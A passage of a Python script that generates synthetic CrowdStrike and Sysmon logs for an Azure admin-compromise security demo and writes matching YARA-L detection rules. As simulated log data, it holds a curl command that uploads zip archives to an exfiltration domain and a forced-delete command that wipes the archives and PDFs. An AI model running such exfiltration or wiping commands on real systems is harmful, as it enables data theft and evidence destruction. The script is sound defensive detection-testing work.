        fc_dt = tar_dt + timedelta(seconds=4)
        rec_num += 1
        cs_events.append(
            (
                fc_dt,
                {
                    "aid": cs_aid,
                    "cid": CROWDSTRIKE_CID,
                    "event_platform": "Win",
                    "event_simpleName": "ZipFileWritten",
                    "id": det_uuid(f"cs_zipwrite:{cycle_num}:{salt}:{a_idx}"),
                    "timestamp": str(int(fc_dt.timestamp() * 1000)),
                    "ContextTimeStamp": str(int(fc_dt.timestamp())),
                    "ComputerName": hostname,
                    "hostname": hostname,
                    "UserName": uid,
                    "UserSid": user_sid,
                    "aip": host_ip,
                    "LocalAddressIP4": host_ip,
                    "TargetFileName": zip_path,
                    "SHA256HashData": zip_sha,
                    "Size": sz_str,
                    "ContextProcessId": tar_pid,
                },
            )
        )
        sys_events.append(
            (
                fc_dt,
                {
                    "UtcTime": fmt_sysmon_utc(fc_dt),
                    "Hostname": hostname,
                    "EventID": 11,
                    "SourceName": "Microsoft-Windows-Sysmon",
                    "ProviderGuid": SYSMON_PROVIDER_GUID,
                    "Level": "Information",
                    "RecordNumber": str(rec_num),
                    "RuleName": "technique_id=T1560,technique_name=Archive_Collected_Data",
                    "ProcessGuid": tar_pguid,
                    "ProcessId": tar_pid,
                    "Image": "C:\\Windows\\System32\\tar.exe",
                    "TargetFilename": zip_path,
                    "CreationUtcTime": fmt_sysmon_utc(fc_dt),
                    "User": ad_user_str,
                    "Category": "File created (rule: FileCreate)",
                },
            )
        )
        staged_archives.append((zip_name, zip_path, zip_sha, src_folder, pdf_list))

    # Stage 4A: Exfiltration via curl.exe and Invoke-WebRequest to vault-drop-<salt>.myownpersonaldomain.com (198.51.100.88:443)
    exfil_fqdn = f"vault-drop-{salt.lower()}.myownpersonaldomain.com"
    for e_idx, (zip_name, zip_path, zip_sha, _, _) in enumerate(staged_archives):
        ex_dt = t0 + timedelta(minutes=23, seconds=15 + e_idx * 45)
        ex_pid = str(5600 + e_idx * 10)
        ex_pguid = det_guid_braced(f"exfil_pguid:{cycle_num}:{salt}:{e_idx}")
        ex_cmd = f'C:\\Windows\\System32\\curl.exe -s -X POST -F "file=@{zip_path}" https://{exfil_fqdn}/upload'

        add_process_pair(
            dt_ev=ex_dt,
            pid_str=ex_pid,
            ppid_str=ps_main_pid,
            pguid=ex_pguid,
            ppguid=ps_main_pguid,
            img="C:\\Windows\\System32\\curl.exe",
            p_img="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            p_cmd=ps_main_cmd,
            cmd=ex_cmd,
            sha256_val=CURL_SHA256,
            rule_name="technique_id=T1041,technique_name=Exfiltration_Over_C2_Channel",
            desc="The curl executable",
            orig_fn="curl.exe",
        )

        net_dt = ex_dt + timedelta(seconds=3)
        rec_num += 1
        sport = str(54320 + e_idx)
        cs_events.append(
            (
                net_dt,
                {
                    "aid": cs_aid,
                    "cid": CROWDSTRIKE_CID,
                    "event_platform": "Win",
                    "event_simpleName": "NetworkConnectIP4",
                    "id": det_uuid(f"cs_net:{cycle_num}:{salt}:{e_idx}"),
                    "timestamp": str(int(net_dt.timestamp() * 1000)),
                    "ContextTimeStamp": str(int(net_dt.timestamp())),
                    "ComputerName": hostname,
                    "hostname": hostname,
                    "UserName": uid,
                    "UserSid": user_sid,
                    "aip": host_ip,
                    "LocalAddressIP4": host_ip,
                    "LocalPort": sport,
                    "RemoteAddressIP4": EXFIL_IP,
                    "RemotePort": "443",
                    "Protocol": "6",
                    "ConnectionDirection": "0",
                    "ContextProcessId": ex_pid,
                },
            )
        )
        sys_events.append(
            (
                net_dt,
                {
                    "UtcTime": fmt_sysmon_utc(net_dt),
                    "Hostname": hostname,
                    "EventID": 3,
                    "SourceName": "Microsoft-Windows-Sysmon",
                    "ProviderGuid": SYSMON_PROVIDER_GUID,
                    "Level": "Information",
                    "RecordNumber": str(rec_num),
                    "RuleName": "technique_id=T1041,technique_name=Exfiltration_Over_C2_Channel",
                    "ProcessGuid": ex_pguid,
                    "ProcessId": ex_pid,
                    "Image": "C:\\Windows\\System32\\curl.exe",
                    "User": ad_user_str,
                    "Protocol": "tcp",
                    "Initiated": "true",
                    "SourceIsIpv6": "false",
                    "SourceIp": host_ip,
                    "SourceHostname": hostname,
                    "SourcePort": sport,
                    "DestinationIsIpv6": "false",
                    "DestinationIp": EXFIL_IP,
                    "DestinationHostname": exfil_fqdn,
                    "DestinationPort": "443",
                    "Category": "Network connection detected (rule: NetworkConnect)",
                },
            )
        )

    # Stage 4B: Anti-forensic deletion of staged .zip archives and source PDFs (T+26m to T+28m)
    del_pid = "6104"
    del_pguid = det_guid_braced(f"del_pguid:{cycle_num}:{salt}")
    del_cmd = f"C:\\Windows\\System32\\cmd.exe /c del /f /q C:\\Users\\{uid}\\Documents\\Cymbal_HQ_*_{salt}_*.zip C:\\Users\\{uid}\\Documents\\SensitivePDFs\\*.pdf"
    del_proc_dt = t0 + timedelta(minutes=26, seconds=10)

    add_process_pair(
        dt_ev=del_proc_dt,
        pid_str=del_pid,
        ppid_str=ps_main_pid,
        pguid=del_pguid,
        ppguid=ps_main_pguid,
        img="C:\\Windows\\System32\\cmd.exe",
        p_img="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        p_cmd=ps_main_cmd,
        cmd=del_cmd,
        sha256_val=CMD_SHA256,
        rule_name="technique_id=T1070.004,technique_name=File_Deletion",
        desc="Windows Command Processor",
        orig_fn="Cmd.Exe",
    )

    del_offset = 5
    for zip_name, zip_path, zip_sha, src_folder, pdf_list in staged_archives:
        d_dt = del_proc_dt + timedelta(seconds=del_offset)
        del_offset += 8
        rec_num += 1
        cs_events.append(
            (
                d_dt,
                {
                    "aid": cs_aid,
                    "cid": CROWDSTRIKE_CID,
                    "event_platform": "Win",
                    "event_simpleName": "FileDeleted",
                    "id": det_uuid(f"cs_del_zip:{cycle_num}:{salt}:{zip_name}"),
                    "timestamp": str(int(d_dt.timestamp() * 1000)),
                    "ContextTimeStamp": str(int(d_dt.timestamp())),
                    "ComputerName": hostname,
                    "hostname": hostname,
                    "UserName": uid,
                    "UserSid": user_sid,
                    "aip": host_ip,
                    "LocalAddressIP4": host_ip,
                    "TargetFileName": zip_path,
                    "SHA256HashData": zip_sha,
                    "ContextProcessId": del_pid,
                },
            )
        )
        sys_events.append(
            (
                d_dt,
                {
                    "UtcTime": fmt_sysmon_utc(d_dt),
                    "Hostname": hostname,
                    "EventID": 23,
                    "SourceName": "Microsoft-Windows-Sysmon",
                    "ProviderGuid": SYSMON_PROVIDER_GUID,
                    "Level": "Information",
                    "RecordNumber": str(rec_num),
                    "RuleName": "technique_id=T1070.004,technique_name=File_Deletion",
                    "ProcessGuid": del_pguid,
                    "ProcessId": del_pid,
                    "Image": "C:\\Windows\\System32\\cmd.exe",
                    "TargetFilename": zip_path,
                    "Hashes": f"SHA256={zip_sha}",
                    "IsExecutable": "false",
                    "Archived": "true",
                    "User": ad_user_str,
                    "Category": "FileDelete (rule: FileDelete)",
                },
            )
        )
        for pdf_fn in pdf_list:
            p_dt = del_proc_dt + timedelta(seconds=del_offset)
            del_offset += 6
            rec_num += 1
            pdf_path = f"{src_folder}{pdf_fn}"
            pdf_sha = det_sha256(f"pdf_sha256:{cycle_num}:{salt}:{pdf_fn}")
            cs_events.append(
                (
                    p_dt,
                    {
                        "aid": cs_aid,
                        "cid": CROWDSTRIKE_CID,
                        "event_platform": "Win",
                        "event_simpleName": "FileDeleted",
                        "id": det_uuid(f"cs_del_pdf:{cycle_num}:{salt}:{pdf_fn}"),
                        "timestamp": str(int(p_dt.timestamp() * 1000)),
                        "ContextTimeStamp": str(int(p_dt.timestamp())),
                        "ComputerName": hostname,
                        "hostname": hostname,
                        "UserName": uid,
                        "UserSid": user_sid,
                        "aip": host_ip,
                        "LocalAddressIP4": host_ip,
                        "TargetFileName": pdf_path,
                        "SHA256HashData": pdf_sha,
                        "ContextProcessId": del_pid,
                    },
                )
            )
            sys_events.append(
                (
                    p_dt,
                    {
                        "UtcTime": fmt_sysmon_utc(p_dt),
                        "Hostname": hostname,
                        "EventID": 23,
                        "SourceName": "Microsoft-Windows-Sysmon",
                        "ProviderGuid": SYSMON_PROVIDER_GUID,
                        "Level": "Information",
                        "RecordNumber": str(rec_num),
                        "RuleName": "technique_id=T1070.004,technique_name=File_Deletion",
                        "ProcessGuid": del_pguid,
                        "ProcessId": del_pid,
                        "Image": "C:\\Windows\\System32\\cmd.exe",
                        "TargetFilename": pdf_path,
                        "Hashes": f"SHA256={pdf_sha}",
                        "IsExecutable": "false",
                        "Archived": "true",
                        "User": ad_user_str,
                        "Category": "FileDelete (rule: FileDelete)",
                    },
                )
            )

    cs_events.sort(key=lambda x: x[0])
    sys_events.sort(key=lambda x: x[0])
    return [e[1] for e in cs_events], [e[1] for e in sys_events], staged_archives, exfil_fqdn


def write_rules(rules_dir: str):
    r1 = """rule demoverse_entra_mfa_fatigue_followed_by_nsg_modification {
  meta:
    author = "Google Cloud Security (Cymbal Group Prototype)"
    description = "Detects an Entra ID MFA push-bombing attack (more than 10 denied errorCode 50074 challenges) followed by a successful login and Azure Network Security Group rule modification by the same Cymbal Group HQ administrator."
    severity = "High"
    priority = "High"
    mitre_attack_tactic = "Initial Access, Defense Evasion"
    mitre_attack_technique = "T1621, T1562.007"
    soar_environment = "Cymbal Group HQ"
    siem_namespace = "cymbal-hq"

  events:
    $mfa_denied.metadata.log_type = "AZURE_AD"
    $mfa_denied.metadata.event_type = "USER_LOGIN"
    $mfa_denied.security_result.action = "BLOCK"
    $mfa_denied.security_result.detection_fields["errorCode"] = "50074"
    $mfa_denied.target.user.email_addresses = $admin_email
    $mfa_denied.principal.ip = $attacker_ip

    $mfa_allow.metadata.log_type = "AZURE_AD"
    $mfa_allow.metadata.event_type = "USER_LOGIN"
    $mfa_allow.security_result.action = "ALLOW"
    $mfa_allow.target.user.email_addresses = $admin_email
    $mfa_allow.principal.ip = $attacker_ip
    $mfa_allow.metadata.event_timestamp.seconds >= $mfa_denied.metadata.event_timestamp.seconds

    $nsg.metadata.log_type = "AZURE_AD"
    $nsg.metadata.event_type = "USER_RESOURCE_ACCESS"
    $nsg.metadata.product_event_type = /Microsoft\\.Network\\/networkSecurityGroups\\/securityRules\\/(write|delete)/
    $nsg.principal.user.email_addresses = $admin_email
    $nsg.principal.ip = $attacker_ip
    $nsg.metadata.event_timestamp.seconds >= $mfa_allow.metadata.event_timestamp.seconds

    $admin_email in %cymbal_identity_directory.email

  match:
    $admin_email, $attacker_ip over 30m

  outcome:
    $risk_score = max(85)
    $mfa_refusal_count = count_distinct($mfa_denied.metadata.product_log_id)
    $modified_nsg_rules = array_distinct($nsg.security_result.description)
    $target_apps = array_distinct($mfa_allow.target.application)

  condition:
    #mfa_denied > 10 and $mfa_allow and $nsg
}
"""

    r2 = r"""rule demoverse_endpoint_tar_archive_staging_and_curl_exfil {
  meta:
    author = "Google Cloud Security (Cymbal Group Prototype)"
    description = "Detects local sensitive archive creation via tar.exe followed by outbound curl.exe HTTPS exfiltration and anti-forensic file deletion on a Cymbal Group HQ admin workstation."
    severity = "Critical"
    priority = "High"
    mitre_attack_tactic = "Collection, Exfiltration, Defense Evasion"
    mitre_attack_technique = "T1560.001, T1041, T1070.004"
    soar_environment = "Cymbal Group HQ"
    siem_namespace = "cymbal-hq"

  events:
    $stage.metadata.log_type = /CS_EDR|WINDOWS_SYSMON/
    $stage.metadata.event_type = "PROCESS_LAUNCH"
    $stage.principal.hostname = $hostname
    $stage.principal.user.userid = $userid
    $stage.target.process.file.full_path = /tar\.exe$/ nocase
    $stage.target.process.command_line = /\.zip/ nocase

    $exfil.metadata.log_type = /CS_EDR|WINDOWS_SYSMON/
    $exfil.metadata.event_type = "NETWORK_CONNECTION"
    $exfil.principal.hostname = $hostname
    $exfil.target.ip = "198.51.100.88"
    $exfil.target.port = 443
    $exfil.metadata.event_timestamp.seconds >= $stage.metadata.event_timestamp.seconds

    $wipe.metadata.log_type = /CS_EDR|WINDOWS_SYSMON/
    $wipe.metadata.event_type = "FILE_DELETION"
    $wipe.principal.hostname = $hostname
    $wipe.target.file.full_path = /\.(zip|pdf)$/ nocase
    $wipe.metadata.event_timestamp.seconds >= $exfil.metadata.event_timestamp.seconds

    $hostname in %cymbal_asset_criticality.hostname

  match:
    $hostname, $userid over 15m

  outcome:
    $risk_score = max(95)
    $staged_commands = array_distinct($stage.target.process.command_line)
    $exfil_destinations = array_distinct($exfil.target.ip)
    $deleted_files = array_distinct($wipe.target.file.full_path)

  condition:
    $stage and $exfil and $wipe
}
"""

    r3 = r"""rule demoverse_hybrid_admin_compromise_composite {
  meta:
    author = "Google Cloud Security (Cymbal Group Prototype)"
    description = "Composite multi-domain detection correlating Entra ID MFA fatigue and NSG modification with admin workstation tar.exe archive staging and curl.exe exfiltration on the same Cymbal Group HQ administrator."
    severity = "Critical"
    priority = "High"
    mitre_attack_tactic = "Initial Access, Collection, Exfiltration"
    mitre_attack_technique = "T1621, T1562.007, T1560.001, T1041"
    soar_environment = "Cymbal Group HQ"
    siem_namespace = "cymbal-hq"

  events:
    $cloud.metadata.log_type = "AZURE_AD"
    $cloud.metadata.event_type = "USER_RESOURCE_ACCESS"
    $cloud.metadata.product_event_type = /Microsoft\.Network\/networkSecurityGroups\/securityRules\/(write|delete)/
    $cloud.principal.user.userid = $userid
    $cloud.principal.user.email_addresses = $admin_email
    $cloud.principal.hostname = $hostname
    $cloud.principal.ip = $attacker_ip

    $endpoint.metadata.log_type = /CS_EDR|WINDOWS_SYSMON/
    $endpoint.metadata.event_type = "PROCESS_LAUNCH"
    $endpoint.principal.user.userid = $userid
    $endpoint.principal.hostname = $hostname
    $endpoint.target.process.file.full_path = /curl\.exe$/ nocase
    $endpoint.target.process.command_line = /\.zip/ nocase
    $endpoint.metadata.event_timestamp.seconds >= $cloud.metadata.event_timestamp.seconds

    $userid in %cymbal_identity_directory.uid

  match:
    $userid, $admin_email, $hostname over 30m

  outcome:
    $risk_score = max(100)
    $compromised_admin = array_distinct($admin_email)
    $compromised_workstation = array_distinct($hostname)
    $attacker_ips = array_distinct($attacker_ip)
    $exfil_commands = array_distinct($endpoint.target.process.command_line)

  condition:
    $cloud and $endpoint
}
"""

    with open(os.path.join(rules_dir, "demoverse_entra_mfa_fatigue_followed_by_nsg_modification.yaral"), "w", encoding="utf-8") as f:
        f.write(r1)
    with open(os.path.join(rules_dir, "demoverse_endpoint_tar_archive_staging_and_curl_exfil.yaral"), "w", encoding="utf-8") as f:
        f.write(r2)
    with open(os.path.join(rules_dir, "demoverse_hybrid_admin_compromise_composite.yaral"), "w", encoding="utf-8") as f:
        f.write(r3)


def compile_cycle(cycle_num: int, base_dt: datetime, registry: dict, out_root: str):
    salt = hashlib.sha256(f"AZURE_ADMIN_COMPROMISE:cycle_{cycle_num:02d}".encode("utf-8")).hexdigest()[:6].upper()
    users = registry["users"]
    workstations = registry["workstations"]
    infra = registry["infrastructure_assets"]
    business_units = registry["business_units"]
    hq_admins_pool = registry["role_pools"]["hq_it_admins"]

    # Rotate victim admin across hq_it_admins (index 0 cruz.f on cycle 1, index 1 dana.g on cycle 2)
    victim_uid = hq_admins_pool[(cycle_num - 1) % len(hq_admins_pool)]
    victim_u = users[victim_uid]
    victim_ws = workstations[victim_u["primary_workstation"]]

    peer_uids = [u_id for u_id in hq_admins_pool if u_id != victim_uid][:3]
    peer_admins = [users[u_id] for u_id in peer_uids]

    dirsync_sa = registry["service_accounts"]["sp-entra-dirsync"]
    dc_asset = infra["CYM-HQ-DC01"]

    active_users_map = {}
    for u in [victim_u] + peer_admins:
        active_users_map[u["uid"]] = u
        mgr_uid = u.get("manager")
        while mgr_uid and mgr_uid in users:
            mgr_u = users[mgr_uid]
            active_users_map[mgr_u["uid"]] = mgr_u
            mgr_uid = mgr_u.get("manager")
    active_users = list(active_users_map.values())

    ws_pairs = [(victim_ws, victim_u)] + [(workstations[pu["primary_workstation"]], pu) for pu in peer_admins]
    infra_list = [dc_asset]

    cycle_dir = os.path.join(out_root, f"cycle_{cycle_num:02d}")
    ent_dir = os.path.join(cycle_dir, "ENTITIES")
    evt_dir = os.path.join(cycle_dir, "EVENTS")
    rules_dir = os.path.join(cycle_dir, "rules")
    os.makedirs(ent_dir, exist_ok=True)
    os.makedirs(evt_dir, exist_ok=True)
    os.makedirs(rules_dir, exist_ok=True)

    ent_ts = fmt_iso_z(base_dt - timedelta(minutes=10))

    # Write ENTITIES/WORKSPACE_USERS.log
    with open(os.path.join(ent_dir, "WORKSPACE_USERS.log"), "w", encoding="utf-8") as f:
        for u in active_users:
            f.write(json.dumps(build_workspace_user_record(u, users, business_units, ent_ts)) + "\n")

    # Write ENTITIES/WINDOWS_AD.log
    with open(os.path.join(ent_dir, "WINDOWS_AD.log"), "w", encoding="utf-8") as f:
        for u in active_users:
            f.write(json.dumps(build_windows_ad_user_record(u, users, business_units)) + "\n")
        for ws, owner_u in ws_pairs:
            f.write(
                json.dumps(
                    build_windows_ad_computer_record(
                        ws["hostname"],
                        ws["fqdn"],
                        ws["ip"],
                        ws["asset_uuid"],
                        ws["business_unit"],
                        "Windows 11 Enterprise",
                        WIN11_OS_VERSION,
                        "AdminWorkstations",
                        business_units,
                    )
                )
                + "\n"
            )
        for inf in infra_list:
            uuid_val, _, _, os_ver = INFRA_UUIDS_AND_MACS[inf["hostname"]]
            f.write(
                json.dumps(
                    build_windows_ad_computer_record(
                        inf["hostname"],
                        inf["fqdn"],
                        inf["ip"],
                        uuid_val,
                        inf["business_unit"],
                        inf["os"],
                        os_ver,
                        "Tier0Servers",
                        business_units,
                    )
                )
                + "\n"
            )

    # Write ENTITIES/UDM_ENTITY_CONTEXT.jsonl
    udm_records = build_udm_entities(active_users, ws_pairs, infra_list, [dirsync_sa], business_units, ent_ts)
    with open(os.path.join(ent_dir, "UDM_ENTITY_CONTEXT.jsonl"), "w", encoding="utf-8") as f:
        for r in udm_records:
            f.write(json.dumps(r) + "\n")

    # Build EVENTS/AZURE_AD.log, EVENTS/CS_EDR.log, EVENTS/WINDOWS_SYSMON.log
    az_events = build_azure_ad_events(victim_u, peer_admins, workstations, dirsync_sa, dc_asset, base_dt, cycle_num, salt)
    cs_events, sys_events, staged_archives, exfil_fqdn = build_endpoint_edr_and_sysmon_events(
        victim_u, victim_ws, peer_admins, workstations, base_dt, cycle_num, salt
    )

    with open(os.path.join(evt_dir, "AZURE_AD.log"), "w", encoding="utf-8") as f:
        for ev in az_events:
            f.write(json.dumps(ev) + "\n")

    with open(os.path.join(evt_dir, "CS_EDR.log"), "w", encoding="utf-8") as f:
        for ev in cs_events:
            f.write(json.dumps(ev) + "\n")

    with open(os.path.join(evt_dir, "WINDOWS_SYSMON.log"), "w", encoding="utf-8") as f:
        for ev in sys_events:
            f.write(json.dumps(ev) + "\n")

    write_rules(rules_dir)

    manifest = {
        "use_case_id": "AZURE_ADMIN_COMPROMISE",
        "legacy_folder": "Demo/Azure Admin Compromise and Data Exfil",
        "cycle_number": cycle_num,
        "cycle_salt": salt,
        "business_unit": "cymbal-hq",
        "soar_environment": "Cymbal Group HQ",
        "siem_namespace": "cymbal-hq",
        "victim_admin": {
            "uid": victim_u["uid"],
            "email": victim_u["email"],
            "ad_sam": f"CYMBAL\\{victim_u['uid']}",
            "ad_sid": victim_u["ad_sid"],
            "workstation": victim_ws["hostname"],
            "workstation_ip": victim_ws["ip"],
            "cs_agent_id": victim_ws["asset_uuid"].replace("-", ""),
        },
        "exfil_indicator": {
            "domain": exfil_fqdn,
            "ip": EXFIL_IP,
            "archives": [a[0] for a in staged_archives],
        },
        "record_counts": {
            "AZURE_AD": len(az_events),
            "CS_EDR": len(cs_events),
            "WINDOWS_SYSMON": len(sys_events),
            "UDM_ENTITY_CONTEXT": len(udm_records),
        },
    }
    with open(os.path.join(cycle_dir, "manifest.json"), "w", encoding="utf-8") as f:
        json.dump(manifest, f, indent=2)

    print(
        f"Compiled AZURE_ADMIN_COMPROMISE cycle_{cycle_num:02d} (salt={salt}): "
        f"victim={victim_u['email']} on {victim_ws['hostname']} ({victim_ws['ip']}) | "
        f"AZURE_AD={len(az_events)}, CS_EDR={len(cs_events)}, WINDOWS_SYSMON={len(sys_events)}"
    )


def main():
    with open(os.path.join(PROTO_DIR, "cymbal_registry_v1_prototype.json"), "r", encoding="utf-8") as f:
        registry = json.load(f)

    out_root = os.path.join(PROTO_DIR, "dist", "use_cases", "AZURE_ADMIN_COMPROMISE")
    c1_dt = datetime(2026, 3, 4, 14, 0, 0, tzinfo=timezone.utc)
    c2_dt = c1_dt + timedelta(days=17)

    compile_cycle(1, c1_dt, registry, out_root)
    compile_cycle(2, c2_dt, registry, out_root)


if __name__ == "__main__":
    main()
